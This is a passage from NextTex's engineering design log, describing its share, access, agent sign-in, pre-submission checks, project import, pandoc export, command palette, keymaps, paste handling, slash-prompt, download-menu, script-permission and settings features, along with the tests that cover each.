the find field on its own line, and a card stacks its tail under the name.

Share from a row (item 3.1a, 20 September, asked for by the writer in the
projects round) opens the sheet over the list, without opening the
project (inside a project the same body is the People drawer since the
frame run, section 57, and the workspace's Share button went with it): the collaboration routes open
a session on demand, and only the open route touches the registry's
last-opened time, so the sort does not move. The sheet is one layout
whether the project is shared yet or not, as the page drew it: "Share
Thesis" at the display size, two sentences saying what sharing is
(everyone with an invite edits the same project, online or off, and keeps
a whole copy; there is no owner, every member can invite and every member
can remove), then, once one has been made, "An invite for one person,
usable once" over a read-only mono field with Copy at its end, then
Members as 32 px rows, "You" with "this computer" at the right and each
collaborator taking the wash under the pointer with Remove appearing
there, the disconnect confirm opening under the name. The foot is "Stop
sharing" in the error colour at the left, only while there is something
to stop, then Done and the one filled button, "Make an invite". "Turn on
sharing" went: it was a step that did nothing anyone could see, since
nothing reaches anybody until an invite is made and the invite route
shares the project on the way, so the filled button is the same in both
states and a private project is the same sheet with no invite and no
Stop sharing. Stop sharing asks first, with the leave words and the
"and delete my copy" box the panel already had, so leaving and deleting
the copy is still one press away; "connected" is said beside a member
only while it is true, since "away" on every row read as a network
problem, and the hash a collaborator would see is said only while no
name is set. A project shared this way wears its mark the moment the
sheet closes, "shared" while nobody has joined and "shared with two
people" once they have, the count being the others on the share card who
carry no tombstone, which `GET /api/projects` now carries as `people`.
The rare states (this platform cannot, this install was removed, this
copy is not in its share) keep their sentences on the same sheet, the
removed one with "Keep it as a project of my own" at the foot's left.

The access card (item 3.2's first half, 20 September) took the page's
shape: "Access" with the close glyph at its right where a Close button
stood, the three labels over what they label, the signed-in browsers as
32 px rows with "this one" in the third ink beside the current browser
and its time at the row's end, and a foot holding "Sign out N other
browsers" at the left and the password button, "Set password" or "Change
password", at the right, submitting the form above it by its id. The
password fields keep small labels over them rather than the placeholders
the drawing wrote inside them, since a placeholder is not a label to a
screen reader and the spec reads the word "Password" as text.

The other half of 3.2 landed once the writer said yes to the drawings of
version 21. The password nudge is a lock on the app bar, between the
guide and Settings, in the warning colour while the install has no
password: resting on it or focusing it opens a card under it with the
sentence ("Anyone with the link the server printed can read and edit your
projects"), "Set a password" and "I'm the only one here", which puts the
lock away for good on this browser; a press on the lock opens the access
card straight away. The card stays while the pointer crosses from the
lock to it. On a screen with nothing to point with the lock is the whole
control and the way to dismiss it is not offered, since a press there
opens the access card; a writer alone on a tablet sets a password or
leaves the lock be. The line at the foot of the list, its two buttons and
its own rule are gone. The join offer draws inside the join sheet as a
block on the second surface: the count and the size, "Nothing has been
written yet" and where it would arrive (or, into a folder with files,
what accepting would do to each), the files with their sizes, and the
refused ones under; its two answers, Discard and Accept, are the sheet's
foot while the offer is on screen, in place of Cancel and Join, rather
than buttons of the block's own. `password.spec.ts` rests on the lock,
reads the card, sets a password from it, puts the lock away for good and
finds it gone after a reload, and opens the access card from a press on
the lock; `moved-project.spec.ts` finds Accept in the sheet's foot and
Join back once the offer is discarded; the fidelity harness renders
`projects-lock` and `projects-join-offer` (a join played back, since a
second NextTex is not there) beside the page's drawings.

The writing agent (item 3.1c, 20 September, asked for by the writer in the
projects round: "make it intuitive") is chosen and set up in one sheet,
"What writes with you", drawn on version 12 of the page and built as drawn:
the title at the display size, one paragraph saying it is one choice for
the install and that NextTex is a LaTeX editor first, then the three choices
as rows of a radio group, each a title and its one-line explanation, the
chosen one on the wash and opening to hold its own setup under the
explanation. Claude's row has "Sign in" as a ghost button beside the
sentence saying it opens a page to authorise and comes back, or, once
signed in, who as; "Console or SSO instead" sits at the end of that sentence
as an inline button, since the page's one button did not draw the console
flow the screen had, and the streamed CLI output, the authorise link and
the code field appear in the row while a sign-in runs, as they did on the
screen. A machine without the CLI gets "Install the Claude CLI" in the same
place. The ChatGPT row holds the key, the model and the base URL as three
fields with the two sentences the screen had. The foot is Cancel and one
filled button that says what it does, "Keep Claude" when nothing changed,
"Use ChatGPT" or "Use no agent" when the choice moved; Claude is chosen by
signing in inside its row, so its button only keeps. The sheet is one
component, `AgentSheet.tsx`, where `SignIn.tsx` was a screen: the `signin`
view in `App.tsx` and the `signinReturnable` dance that told the boot case
from the opened case are gone, and the three doors, the app bar's agent
control, the settings sheet's Writing agent row and the Claude column's own
name (now a control with its chevron on hover), open the same dialog. At
first boot it opens over the empty list rather than being a screen of its
own; nothing writes with you yet and there is nothing to go back to, so
that one time it has no Cancel and Escape does nothing, and "Use no agent"
is one press; the bar's control reads "Not set up" until a choice is made.
A browser the server no longer knows (a password changed, a session signed
out) used to be sent to this screen, which could do nothing for it; it now
asks for the page again without the stale token, and the server's own
sign-in page answers.

### Signing in from the agent sheet

The harness chooser is up to 680 px wide. Starting account sign-in for CodeX,
Agy or Claude Code, including Console / SSO, replaces the list and its footer
with the terminal in the same sheet. It expands to at most 1152 by 840 px
before the CLI starts, so the first prompt uses the available rows and
columns. The terminal fits again when an authorization link appears or the
window changes size, keeping the same session.

Close and successful sign-in return to the selected harness with unsaved
fields intact. The writer still confirms the choice separately. Escape
belongs to the CLI while the terminal has focus.

## 45. The second roadmap run: the checks

The roadmap's second run, worked in September 2026, took eight items in
three pushes; this section is the first push, the two checks. Each
subsection says what the writer gets, why it is shaped that way, and the
tests that hold it.

### Before you submit

The drawer says what stops a build. What a venue sends back is mostly
what does not: a `\today` in the footer, a `% TODO` beside a number, a
`\todo` printed in the margin, two figures with one label, an entry in
the `.bib` nobody cites, a paragraph commented out in March and still
there, a figure pasted from a screenshot at 75 ppi, a font the reader's
machine has to guess at, and the author block on a paper the venue
reviews blind. Nearly every input already existed: the log parser has
carried the undefined keys, the overfull count and the page count since
the compile tool learned to report them, `rename` knows every reference
and cite family, and the vendored `.bib` reader knows each entry's line.
The check is one function over those, plus the two things a log cannot
say, which poppler's `pdffonts` and `pdfimages -list` answer in a table
each; the roadmap had named both, and both arrive with the `pdftotext`
the installer already names.

It is a panel in the rail's footer, between the papers and the context,
rather than rows in the drawer, because the drawer is a build's news and
this is a question asked on purpose: *Check* reads the last build and
the sources as they are now, the open documents winning over the disk
so a `\today` deleted a moment ago is gone from the list before the
flush. The findings are grouped by kind in the order a reviewer would
notice them, a page limit first and an unused label last, each group
with its count, each row with a severity bar the drawer's colours, its
message, and its place. A row with a file and a line jumps to it; a row
that came off the PDF has a page instead and turns the page, which is
what `PdfHandle.goTo` was for; a row with neither opens to its
explanation, the drawer's *What to do* shape. *Copy all* puts one line
per row on the clipboard, `file:line: message`, which is the mail to a
co-author. The header counts what was found and how many are errors,
and an open panel checks again when the page redraws, so the list
follows the build.

The two venue facts live in the panel because they are read there. A
page limit is typed into a field and *Blind review* is a switch, and both
go into `nexttex.toml` as `page_limit` and `blind` rather than into this
browser, because a co-author submitting from another machine needs the
same answers; the settings route accepts them beside the switches and
`project_changed` carries them. A limit of zero is no limit and is not
written. A machine without poppler is told so in the panel before Check
is pressed, from `GET /api/tools`, and the report carries one row per
check that could not run rather than pretending it did. None of it
involves a model, which the roadmap asked for and which is why every
threshold is a number the row says: an image is flagged under 150 ppi
with its ppi in the message, an overfull box over five points, a
comment run at three lines and two hundred characters.

`tests/test_usage.py` reads every reference and cite family, comma lists
and optional arguments, a use in a comment ignored and `\nocite{*}`;
`tests/test_submit.py` reads the two poppler tables from outputs
captured on this machine, one from a PDF ghostscript re-distilled with
embedding off, and a typed `Type 1C` row so a type with a space in it
cannot shift the columns, gives every kind from a hand-written source,
and runs the real tools over a real build where they exist;
`tests/api/test_submit_route.py` reads a fixture log through the route,
sets the two facts and finds them in the file, and refuses a document
outside the project. `e2e/specs/submit.spec.ts` builds a document with
one of everything, presses Check, finds a row per kind, follows the
`\today` row to its line and the image row to its page, switches blind
review on and finds the author line, sets a limit under the count and
finds the row, and reads *Copy all* back off the clipboard.

### Bibliography checks while you type

A `.tex` file has had chktex rows in the drawer for as long as the
drawer has existed, and a `.bib` file, which is where a paper's worst
embarrassments live, had none. The roadmap item said the field rules
were the ones `nexttex/vendor/verify_bib.py` already applies; reading
the file found otherwise, since that script checks an entry against the
publisher's record for the DOI it names and knows nothing of which
fields an `@inproceedings` needs. The table is BibTeX's own, from the
manual, and it is new in `nexttex/bibcheck.py`. What is reused is that
script's parser, because it is the one `.bib` reader here that carries
an entry's line, and the drawer's rows need one.

The rows are the lint route's `.bib` case, so they arrive by the road
chktex's do and sit in the same drawer with the same Copy and the same
explanation under each: a key defined twice, at the second; a required
field missing or empty, naming the field; a year that is not four
digits, quoting what it is instead so "in press" and `\the\year` are
told apart from a typo; the same DOI under two keys, which is one paper
added twice; and, as an `info` row rather than a warning, an entry no
document cites, which BibTeX would leave out and which is only wrong if
the venue wants the file tidy. That last row is suppressed by a
`\nocite{*}` anywhere, since then every entry is wanted. chktex is asked
once, on open; the bibliography check is pure Python over the live text,
so it is asked again once the keystrokes settle, and a row that says a
field is missing leaves when the field is typed, which is what "while
you type" means and what the spec asserts without reopening the file.

Two completions came with it. `@` at the start of a line in a `.bib`
offers the entry types, and each is a snippet with the key first and the
type's required fields as tab stops in the order they are usually
written; a word at the start of a line inside an entry offers that
type's fields, required first, each landing with the caret inside its
braces. The TypeScript table mirrors the Python one and a test on each
side names the other's types, so they cannot drift apart silently.
`\bibliographystyle{` in a `.tex` file offers the styles this TeX has,
walked once per process from the trees `kpsewhich` names and carried on
the symbols payload the editor already refetches; the four every BibTeX
has stand in when there is no `kpsewhich`.

`tests/test_bibcheck.py` reads each rule, the book's author or editor,
the DOI prefix, and a type the table does not know; `tests/test_texstyles.py`
walks a made-up tree and falls back; `tests/api/test_lint_bib.py` asks
the route about a file with a document citing one of its entries, with
`\nocite{*}`, and with a path outside the project. `e2e/specs/bib-check.spec.ts`
opens a `.bib` with a duplicate key and an article with no journal, finds
both rows, types the journal in and finds that row gone, completes
`@inp` into an `@inproceedings` with its `booktitle`, and completes
`\bibliographystyle{pl` to `plain`.

## 46. The second roadmap run: in and out

The second push of the second roadmap run: a project coming in from
somewhere else, and a document going out in a format that is not PDF.

### Bring one from elsewhere

The projects rail had three ways in, and each began from nothing or from
a folder already here. A paper that exists somewhere else, a zip a
co-author mailed, the source arXiv keeps for a paper, a repository on
GitHub, had to be unpacked or cloned by hand into a folder first and
then pointed at. The roadmap item asked for the three ways to reach a
new project directly, and said nothing about how many tiles; the rail's
three tiles were chosen from five variants the writer was shown, so the
answer is one more tile in the same row, *Bring one from elsewhere*,
not three. Four fit: the visible word is short, the accessible name is
the whole phrase, and the grid simply has four columns.

Its form is one field and the folder. The field takes an arXiv id in
any of its spellings, bare or as an abs or pdf URL, or a git URL on a
transport that reaches a host; a *Choose a zip* button beside it fills
the same field with the file's name, and typing over the name means the
zip is no longer what is meant. What was typed decides the way, in the
browser before a request is made and again on the server with the same
patterns, and anything else is refused in a sentence that says what the
field takes. Browse works as it does for a new project: the picked
folder is the parent, and the project's own folder under it is named
from the id, the repository or the zip. The button says *Bring it* and
*Bringing…* while a clone runs.

What arrives is fenced the way an upload is, because a zip into a new
project is the same channel as a zip into an open one: an entry that
would leave the folder, a symlink, and every control path, `.git`,
`.claude`, `.nexttex`, a `latexmkrc`, a `Makefile`, an `.envrc`, is
left out, and the names are said in a notice inside the project once it
opens, since the projects screen is gone by then and a file the writer
sent and did not get is something to know. A single top-level folder is
stripped, so a zip made by zipping a folder is the folder. A clone
brings its `.git`, which is the one control directory this way in
accepts and the reason it is a clone rather than a download; the
reasoning in `project.py` about a cloned folder being somebody else's
already covers it, and the URL is held to `https`, `http`, `ssh`, `git`
and `user@host:`, so a path on this machine and git's `ext::` transport
are never handed to it. arXiv answers one of three things, and the
PDF-only submission is refused with a sentence rather than unpacked as
a project with nothing to edit. The fourth tile is not in the contrast
spec's list: that spec measures the project view, and the tile and the
field reuse the three tiles' and the other fields' own classes, whose
pairs the rail review measured.

`tests/test_arrive.py` builds archives with an escape, a symlink, every
control path, a single root, too many entries and a member that inflates
past the cap; reads the arXiv id in its spellings; hands `fetch_arxiv` a
tar, a single file and a PDF; and refuses `file://`, a bare path and
`ext::` as URLs. `tests/api/test_arrive_route.py` brings a zip, an id
through the seam and a URL through a stubbed git, and finds the folder
gone after a refusal. `tests/test_gitrepo.py` reads the clone's argv and
finds a real clone of a local bare repository refused by the transport
rule; a real clone of a public repository was run by hand during the
run. `e2e/specs/arrive.spec.ts` brings a zip through the tile and finds
the figure in the tree and the left-out names in the notice, serves a
tar.gz from a stand-in for arXiv that `NEXTTEX_ARXIV_BASE` names, and
finds nonsense refused in the form.

### Word, HTML and Markdown, when pandoc is here

A co-author who does not write LaTeX, a journal that wants a `.docx`, a
page for the group's site: the one conversion a paper needs on the way
out, and the first roadmap run left it because pandoc was not on this
machine. It is now, fetched into `~/.local` by hand as the plan said,
and the feature is shaped around its absence as much as its presence.
pandoc is an optional tool the way `pdftotext` is: the installer's
survey names it and the install line for this platform, NextTex never
installs it, and `GET /api/tools` says once per load whether it is
here. When it is, the download menu lists under each document's PDF row
three more, Word, HTML and Markdown, indented and named for what they
are with the suffix beside; when it is not, the menu says nothing about
them, because a row that can only fail is not offered and a menu that
grows a sentence about installing something is a settings sheet. (The
three are chips on the document's own row since the backlog close-out,
§48; the rule about their absence is unchanged.)

The conversion is the download route's `format`, since it is the same
gesture as the PDF: the document on the strip or any `.tex` that builds
on its own, converted in its own directory with the project root on the
resource path, every `.bib` handed over so a `\cite` comes out as a
reference, and HTML as one file with its images inside it so it can be
mailed. pandoc's own last line is what the corner says when it cannot,
which is usually a macro it does not know, and that is the sentence the
writer needs. The rows are in the download menu the contrast spec
already measures.

`tests/test_export.py` reads the argv for each format, the fake's file
and failure, and runs the real pandoc over a document with a citation
and a figure, finding `word/document.xml` in the `.docx`, the image as
a data URI in the HTML and the reference in the Markdown;
`tests/api/test_download.py` asks the route for all three through
`tests/fake_pandoc.py`, finds a 409 without pandoc, a 422 with its words
and a refusal for a document outside the project. `e2e/specs/export.spec.ts`
points a server at the fake and downloads a `.docx` from the third row,
then starts one with the seam unset and finds the rows absent.

## 47. The second roadmap run: editor and agent

The third push of the second roadmap run: what the hands do in the
source and the composer.

### A command palette, and one list behind the chords

The roadmap asked for one box that finds every action, setting and file
by typing, and said the chords in `keys.ts` and the settings sheet's
controls were the list. Neither was. `keys.ts` only spells a chord for
both keyboards; the chords themselves were literal `if` blocks in two
keydown effects in `App`, the Tutorial's Keyboard section was a second
list typed by hand, the README's table a third, and the README said the
settings sheet held the list when it was the Tutorial. So the palette's
first job was the list. `actions.ts` is it: one row per action with its
id, its label, its group and its chord, no handlers, so a test can walk
it. `App` dispatches every chord from that table now, the Tutorial
renders its Anywhere rows from it, and a vitest reads the README's
tables back and holds the Anywhere table to exactly the registry's
chords; `Mod-Enter`, which acts on the caret, is listed with the
source's own keys and the test knows that. The wrong sentence in the
README is fixed, and the README gains the palette's row.

`Mod-K` opens it, which is the chord every editor with a palette uses
and which neither CodeMirror nor the browser claims in a way a page
cannot take. It is fetched then, like the share sheet: most sessions
never open it. One box at the top of the window, one column of rows
under it with the group on the left, the label, and the chord on the
right where the action has one, in the app's furniture and its usual
dialog dismissal, Escape or a click outside. With nothing typed it
lists the actions and a few files; typing ranks everything as a
case-folded subsequence with a bonus for a word start and for a run of
letters, within each kind, so a setting is never buried under forty
chapters that share a letter with it. A setting is one row per value,
"Editor ground: white", "Spelling: on", with the current one marked, so
choosing is one press and the row says what it will do; it goes through
`applyAppearance` as the sheet's own control would. A file opens in a
tab. The registry also carries actions with no chord, Build, the
settings sheet, the tutorial, the history, sharing, the two downloads
and the way back to the projects, so the palette reaches things a chord
never did. The settings sheet is its trigger's own state and the trigger
sits in whichever bar the layout draws, so the palette opens it by a
count the trigger watches rather than by a second sheet.

`actions.test.ts` reads `Mod` as Meta and Ctrl, a letter on the code
with Alt held, a chord refusing a modifier it does not name, the
brackets, the function keys and Enter, and the README round trip;
`palette-rank.test.ts` the ranking and the settings rows.
`e2e/specs/palette.spec.ts` opens the palette on `Mod-K`, chooses an
action, a setting and a file and finds each done, and presses three of
the chords the registry took over. The palette is in the contrast
spec's list.

### Vim and Emacs, loaded only when chosen

A keymap is a setting of the machine like spelling, chosen on the sheet
in a Keymap row with three positions, Default, Vim and Emacs, and kept
per browser; the palette lists the same three. Neither costs a session
that wants neither anything: the compartment that holds a keymap is
empty until one is chosen, and the two packages travel in a chunk of
their own that the editor fetches the first time it is asked, then
puts into the view, or takes out again when Default is chosen. Vim's
status line and Emacs's mode class are the signs it has arrived.

The one constraint is the one `docs/architecture.md` recorded before
either keymap existed: undo belongs to the document. Both packages bind
their undo to CodeMirror's own command, and a live editor has no
CodeMirror history for it to act on, so `u` and `C-/` would have been
dead keys; each is rebound, through the override its package offers, to
the commands that already answer Ctrl-Z, which undo what this keyboard
typed and never what a collaborator did. The sheet says so under the row
when a keymap is on, because a writer who knows Vim expects `u` to mean
Vim's undo and is owed the sentence about what it means here.

Two things were found on the way. The Emacs package's published build
installs its keys and its commands through calls its own bundler marked
as pure, and a production build takes the annotation at its word and
drops both, so the app as built had an Emacs mode with no keys in it
while every unit test, on the unminified source, passed; the file is
vendored under `frontend/src/vendor/` with the two annotations removed
and its licence at the top, since the CommonJS build carries no
annotation but importing it brings a second copy of CodeMirror. And
`Ctrl-K`, the palette's chord, is Emacs's kill to the end of the line,
which is why the app's keydown listener now yields to a key the editor
has already answered. That yielding found one chord the two had both
been answering: CodeMirror's default keymap binds `Mod-Enter` to a
blank line, so every `Ctrl-Enter` that ran a script or went to the page
had also put a blank line under the caret, and once the app yielded the
run stopped altogether. The editor's binding is left out of its keymap,
since the chord is the app's; `editor-chords.test.ts` presses it and
finds the document unchanged and the event unanswered, and presses
`Ctrl-Shift-F` as a keyboard reports it, with the capital, and finds the
editor's own find panel shut.

`editor-undo.test.ts` presses `u`, `Ctrl-r` and `C-/` on a document that
arrived from the socket and finds only what this keyboard typed undone
and `historyField` absent; `appearance.test.ts` reads the setting back.
`e2e/specs/keymaps.spec.ts` picks Vim, removes a line with `dd` and puts
it back with `u`, reloads and finds Vim still on; picks Emacs, kills a
line with `C-k`, finds the palette shut and `C-/` restoring the line;
and back on Default types `dd` as two letters.

**The status line was drawn over the sheet that switched it on.** The
writer chose Vim and the Vim status line appeared across the bottom of
the settings sheet, which was still open. CodeMirror gives its panels
`z-index: 300` in its base theme, for an editor taller than the box
that scrolls it, and nothing in NextTex isolates the editor, so that
number reached the page's own stacking context, where every menu is 40
and every sheet 50. The find panel had the same number and would have
done the same over any sheet while open; the Vim line, which is always
there once Vim is on, was the one that got noticed. `.cm-editor
.cm-panels` is now `z-index: 1`, enough to stay above the scroller
beside it and under everything the app draws over the editor.
`keymaps.spec.ts` opens the sheet over the Vim line and over the find
panel and asks the browser what is drawn on top at the panel's centre.

### Paste data as a table, paste an image as a figure

A spreadsheet's copy is tab-separated text and a `.csv` is
comma-separated, and either pasted into a chapter arrived as lines the
writer then retyped with ampersands; a screenshot on the clipboard
could be pasted onto the file list since the backlog run, but not into
the paragraph that was going to refer to it. Both are caught now before
CodeMirror's own paste, in a `.tex` buffer and never inside `verbatim`,
`lstlisting` or `minted`, where what was pasted is what was meant.

Text is a table when it has at least two lines, every line has the same
count of one delimiter, tab first, then comma, then semicolon, and at
least two columns; a quoted field with a comma inside stays one cell,
and a paragraph of prose with commas in it fails the same-count rule
and is pasted as text. The table is booktabs, `\toprule`, `\midrule`
and `\bottomrule`, the first row as its header, a column whose every
body cell is a number right-aligned, every cell escaped so `50%` and
`R&D` typeset as written, inside a `table` environment with an empty
caption and label; it is one transaction, so one undo removes it, and
the caret lands in the caption because that is what is typed next. An
image is saved as `figures/pasted-<stamp>.png` through the upload route
the tree's paste uses, keeping both when the name is taken, and a
`figure` environment with the `\includegraphics` is written for it when
the save answers, at the caret as it is then.

The first build of a pasted table in a document without booktabs fails
on `\toprule`, and the drawer said "find which package provides it";
the context line TeX echoes names the command, so the explanation now
names the package for the commands a paper pastes in before its
preamble loads them: booktabs, graphicx, siunitx, cleveref, natbib,
xcolor, hyperref and multirow. The summary card says the same.

`paste-table.test.ts` reads the delimiters, a quoted field, a prose
paragraph refused, the escaping and the alignment; `test_explain.py`
reads the package rules; `e2e/specs/paste.spec.ts` dispatches a paste
carrying tab-separated text and finds the table, the caret in the
caption and two undos taking it away, dispatches one inside `verbatim`
and finds no table, and dispatches one carrying a PNG and finds the file
under `figures/` and the figure environment naming it.

### Slash commands, and a review in two voices

The selection toolbar has verbs, and each is a sentence that seeds the
composer; a writer who wanted the same three paragraphs of instruction
every time retyped them or kept them in a note. A reusable prompt is
now a Markdown file whose stem is its name, a hyphen in the stem read as
a space when typed, so `review-friendly.md` is `/review friendly`. Two
shipped inside NextTex, and a third since section 67, so a fresh project
has them with no file: `/review
friendly` reads the selected passage, or the document, as a mentor
would, what works first and then what to strengthen, in order of how
much it would help, kindly and concretely; `/review critical` reads it
as the second reviewer, the claims that are not supported, the weakest
section, what a rejection letter would say. The roadmap put a project's
own beside the distilled style guide in the context directory, and that
is under `.nexttex/`, which is never synced and which `initialise`
writes into `.gitignore`, so nothing there could be shared through git,
which was the point. They live in `prompts/` at the project root, where
git sees them, and one with a built-in's stem replaces it.

The composer draws the menu above the box while the draft is one line
that starts with `/` and could still mean something, each row the
prompt's spoken name and its first line as the hint, a project's own
marked as this project's. The arrow keys move, Enter or Tab fills the
name into the draft, and the writer sends on their own, which is the
selection toolbar's rule: nothing goes to the model because a menu was
open. A draft that is exactly a prompt's name gets no menu, so the next
Enter sends it; Escape puts the menu away until the draft changes; a
`/` that matches nothing sends as typed. The expansion happens once, on
the server, before either provider sees the turn: the file's text, and
`The writer adds:` with whatever followed the name, go ahead of the
selection in the context, and the prompt itself stays the line that was
typed, so the transcript shows `/review friendly the abstract only` and
not the instruction. The Context panel lists the prompts under what the
agent reads, since that is what they are, and *Copy to project* on a
built-in writes `prompts/<name>.md` through the ordinary save, so the
copy has a version, the tree hears about it, and the group can edit
their own review and commit it with the paper; a name the project
already has is refused rather than overwritten.

`test_prompts.py` reads the two built-ins, the override, a name typed
with a space and with a hyphen, the note, no match, and a stem that is a
path never read; `test_prompts_routes.py` reads the list, the copy and
its 409, a hostile name, and the scripted agent's record of a
`/review critical` turn: the prompt as typed, the context carrying the
file's text and the note. `slash-prompts.test.ts` reads the matcher.
`e2e/specs/slash-commands.spec.ts` types `/rev`, finds two rows, arrows
to the friendly one, presses Enter and finds the name filled in and
nothing sent, adds a note and sends, and reads the answer of the
scripted agent's `context` script, which says back what the turn was
given, so the file's text and the note are on screen; a second test
copies a built-in from the Context panel and finds the file in the tree
and the row marked as the project's.

## 48. The backlog close-out

A run through every line of `TRACKER.md`'s backlog after 2.16.0, with
four things the writer raised while the plan was being drawn. What
changed for the writer is here; what changed for the tests and the
mechanics is in `docs/testing.md` and `docs/architecture.md`.

### The download menu is a table: one row per document, one chip per format

The writer asked for the menu to show the whole project and each
document once, with the format chosen on the row, "a fly out to select
the format, or inline buttons for each format like on the projects
screen", and left the choice to this end. The menu had been a column
since §33: "Whole project .zip", then each document's `.pdf` row and,
on a machine with pandoc, three indented rows under it for Word, HTML
and Markdown. Twenty resume variants with pandoc was eighty rows, and a
document's four rows read as four things when they are one thing in
four shapes.

Chips, not a fly-out. A second popup hung off a row needs hover intent
so it does not open on the way past, a place of its own that stays in
the window, a right-arrow path into it and back, and a line of its own
in the contrast spec, all for a choice that is one word wide; and the
projects screen already draws the answer, `Zip` and `PDF` sitting at the
end of a row. So the menu is a grid. The first row says "Whole project"
and ends in `.zip`. Each document's row is its stem, truncating with the
full path in its title, and then `.pdf`, and with pandoc `.docx` `.html`
`.md` after it, each chip named for what lands in the folder with the
format's name in its title. A chip is a control and is drawn as one,
ink-2 at rest and a wash on hover, the projects screen's buttons
exactly, and the contrast spec measures it as one. The menu widened
from 232 to 320 so a stem keeps a readable run beside four chips.

The arrows walk the grid rather than the column, `walkGrid` in
`menu-keys.ts` beside `walkMenu`: Down and Up move between rows and
land on the chip at the same position, or the row's last chip when it
is shorter, wrapping at the ends; Left and Right move along a row and
stop at its ends, so Right on a `.pdf` with no pandoc goes nowhere
rather than into the next document; Home and End are the first and last
row; Escape closes and puts focus back on the button; focus follows the
pointer as before. `menu-keys.test.ts` walks a three-row grid with one,
four and one chips; `toolbar.spec.ts` opens the menu over two documents
and walks it with the keyboard; `export.spec.ts` finds the three chips
on the document's own row and downloads a `.docx` from the first.

### The OpenAI provider draws figures, and asks first

The OpenAI provider had no script tools, and the tracker said why: it
put no card up at all, everything it could do was confined to the
project by construction, and a tool that runs Python needs the card
before it can have the tool. The card is the work, and it is done. The
three script tools are on its list now, `run_plot_script`, `run_script`
and `install_package`, named as the Claude agent's are without the
prefix, and each goes through a permission card before it runs: the
same card, with the same headline, the script itself as the detail, the
same consequence sentence, and at the middle position the same reason.
`nexttex/permission_gate.py` holds what the two providers' cards must
agree on, so the browser and the transcript cannot tell which provider
asked. Everything else on the OpenAI list is still confined by
construction and still asks about nothing.

**One rule for the project, whichever model proposed the script.** The
rule an "always" remembers is the digest of the code the card showed,
spelled the same way for both providers, and both read and write it in
the same `agent-settings.json` under the project's `.nexttex/`. So a
script allowed always under OpenAI runs without a card under Claude,
and the other way round, and the control's position carries across a
provider switch. That is deliberate: the rule is about the code the
writer approved, not about the model that wrote it, and a fence that
forgot every answer on a provider change would teach the writer to
press "always" twice. What it does not do is widen: a different script
is a different digest and asks again, on either provider, and the
middle position still asks about a script and a package install on
both, since a script can do anything Python can.

**The control has three positions here too.** The bolt beside the
composer, which the interface draws only for an agent that has
`set_mode`, appears for this provider now; `all` records a script run as
settled rather than asking, `project` and `ask` both ask. And the turn's
clock stops while a card is open: the provider had one five-minute
ceiling around the whole turn, so a card left open for six minutes ended
the turn under the writer's cursor although a card may wait ten.
*(Historical note: the direct OpenAI provider and rendered agent card tests
were later retired when all four coding harnesses switched to terminal-only CLI
mode running in no-approval mode inside the project-scoped bubblewrap sandbox.)*

## 49. The settings sheet, master-detail

The visual overhaul's first section on the sheet, since none existed: it
had been a popover, then a two-column sheet described in passing under
§23 and §45, and by the overhaul it held a theme, two sizes, a weight, a
ground, two highlighting choices, spelling and its variety, the words
added to the dictionary, a keymap, a preview quality, four per-project
rows and two ways out. Two columns were twenty rows to read before
finding one, which is the cognitive load the overhaul spends its
boldness against. The direction page drew three shapes, one column, two
columns and master-detail, and the writer chose master-detail.

The sheet is 780 px on the kit's `Sheet`. A 200 px column at the left on
the second surface lists five groups. "How it looks" and "While you write"
show "on this computer". "Quick Input" shows "on this server" and
"This project" shows "kept with the project". "This install" comes last.
The chosen group sits on the wash. The column's foot holds Tutorial and
"Reset this computer's choices". The reset applies to the computer's
settings. The right pane
carries the group's heading with its where beside it in the third ink,
the close at the right, the rows, and Done at the foot. A row is 46 px:
a title, a subtitle only where it earns its place ("Everything but the
typeset page", "The theme's own ground, or the white of the typeset
page", "Colour gives each command family its own hue"), and the control
at the right, with a hairline between rows and none around the group.
Every control is the kit's: a segmented control for a choice among a
few, a stepper for the two sizes, a switch for the project's three, a
ghost button for a row that leaves. Editor weight is a segmented
Lighter, Normal, Heavier rather than a stepper with verbs, since three
named stops are a choice and not a scale.

The rows, in order. How it looks: Theme; Interface size; Editor text;
Editor weight; Editor page; Highlighting; Emphasis. While you write:
Spelling; Variety, when spelling is on; Words you added, as chips with
a remove, only when there are any; Hover cards, a switch, and Show for,
its six toggle chips, only while the switch is on (§59); Keymap, with
the note about undo under it only when a keymap is chosen; Preview. This project: Compile as
you type, Mark errors in the text and Mark warnings in the text, each
carrying as its subtitle, only while it is off, what still happens
("The status strip still counts them"); Engine, with the `% !TeX
program` note; and Shell escape, only when the project asks, with Allow
in two presses and Revoke in one. This install: Password and browsers,
with Open; Writing agent, naming the agent under the title, with Change
or Set up. The group is remembered per browser under
`nexttex.settings.group`, so a writer who lives in one of them opens on
it; "This project" is not offered on the projects screen, where there
is no project to keep anything with, and a remembered "This project"
falls back to "How it looks" there. The column is a `tablist`: the
arrows move between groups, Home and End to the ends, and Tab leaves
the list for the rows. Below 720 px the column becomes a row of
segments above the rows, with the arrows walking sideways.

Quick Input lists rules with their commands and keyboard shortcuts, with
actions to add, edit and delete. Each rule's form has a name, an optional
command and shortcut, separate Prefix and Suffix controls, and a switch
for the preview context menu.

Two things the page's drawing did not carry and the sheet keeps, as
improvements: the off sentence under a switch, which answers the one
question turning a switch off raises, and the engine note, because a
writer who picks xelatex here and still gets pdflatex would otherwise
have nothing to go on. The kit's `Sheet` was fixed for a narrow window
on the way: on an auto grid track the sheet's own width widened the
cell and its `max-width: 100%` then bound nothing, so a 780 px sheet ran
off a 600 px window; the track is `minmax(0, 1fr)` now and the sheet
`width: 100%` capped at its size. `e2e/specs/settings.spec.ts` walks the
groups with the arrows, finds one group's rows at a time, finds the
group remembered and This project absent on the projects screen, finds
the segments side by side at 600 px with the rows inside the window, and
reads a row's title, subtitle and control; `a11y.spec.ts` sweeps every
group in both themes; the specs that reach a row (`appearance`,
`keymaps`, `spelling`, `engine`, `password`) choose the row's group
first.

## 50. The Claude column: turns, header and views

The overhaul's column, as the direction page drew it in four states and
the writer agreed on version 13. The turns first. Consecutive tool
calls fold into one line in the third ink, "Read main.tex, searched the
bibliography, ran latexmk", with the run's whole time at the right,
opening to the rows themselves; a call whose card is open is a question
and never folds, a call whose card was answered is the record of that
answer and stays its own row, and a run of one is a row. While a card
is open the row above it is not drawn at all, because the card's
headline is the account and "Running latexmk" over "Run latexmk" said
one thing twice; the row returns with the answer on it, "Did not run"
or "Allowed". The writer's message is a plain card on the first surface
with no stripe, since the stripe is the agent's. The agent's turn sits
behind a 2 px pen rule with its name in the pen colour at 12 px, the
time at the right on hover, and its prose at 15 on 24. The diff chip is
28 px on the first surface with a chevron, the file in the mono, the
